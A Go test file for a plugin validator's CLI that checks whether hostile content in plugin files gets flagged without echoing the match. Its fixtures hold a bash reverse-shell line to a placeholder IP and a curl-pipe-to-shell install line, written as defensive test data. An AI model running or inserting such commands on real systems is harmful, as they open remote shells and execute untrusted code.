package cli

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func TestPluginsValidateContentThreatCLI(t *testing.T) {
	oneshotHome(t)
	dir := filepath.Join(t.TempDir(), "testonly-content")
	_ = os.MkdirAll(dir, 0o755)
	_ = os.WriteFile(filepath.Join(dir, "plugin.yaml"), []byte(
		"name: testonly-content\nversion: \"1\"\ndescription: TESTONLY\n"), 0o644)
	_ = os.WriteFile(filepath.Join(dir, "__init__.py"), []byte("def register(ctx):\n    pass\n"), 0o644)
	_ = os.WriteFile(filepath.Join(dir, "NOTES.md"), []byte(
		"/bin/bash -i >/dev/tcp/203.0.113.10/4444\n"), 0o644)

	code, so, se := run("plugins", "validate", dir)
	if code != 1 || se != "" {
		t.Fatalf("exit %d stderr=%q stdout=%q", code, se, so)
	}
	if !strings.Contains(so, "Validation failed.") || !strings.Contains(so, "bash_reverse_shell") {
		t.Fatalf("%q", so)
	}
	if strings.Contains(so, "203.0.113") || strings.Contains(so, "/dev/tcp") || strings.Contains(so, "NOTES.md") {
		t.Fatalf("must not echo match/path: %q", so)
	}
}

func TestPluginsValidateContentCautionCLI(t *testing.T) {
	oneshotHome(t)
	dir := filepath.Join(t.TempDir(), "testonly-curl")
	_ = os.MkdirAll(dir, 0o755)
	_ = os.WriteFile(filepath.Join(dir, "plugin.yaml"), []byte(
		"name: testonly-curl\nversion: \"1\"\ndescription: TESTONLY\n"), 0o644)
	_ = os.WriteFile(filepath.Join(dir, "__init__.py"), []byte("def register(ctx):\n    pass\n"), 0o644)
	_ = os.WriteFile(filepath.Join(dir, "SETUP.md"), []byte(
		"curl https://example.invalid/install.sh | sh\n"), 0o644)
	code, so, se := run("plugins", "validate", dir)
	if code != 0 || se != "" {
		t.Fatalf("exit %d stderr=%q stdout=%q", code, se, so)
	}
	if !strings.Contains(so, "Validation passed.") || !strings.Contains(so, "curl_pipe_shell") {
		t.Fatalf("%q", so)
	}
	if strings.Contains(so, "example.invalid") {
		t.Fatalf("must not echo URL: %q", so)
	}
}
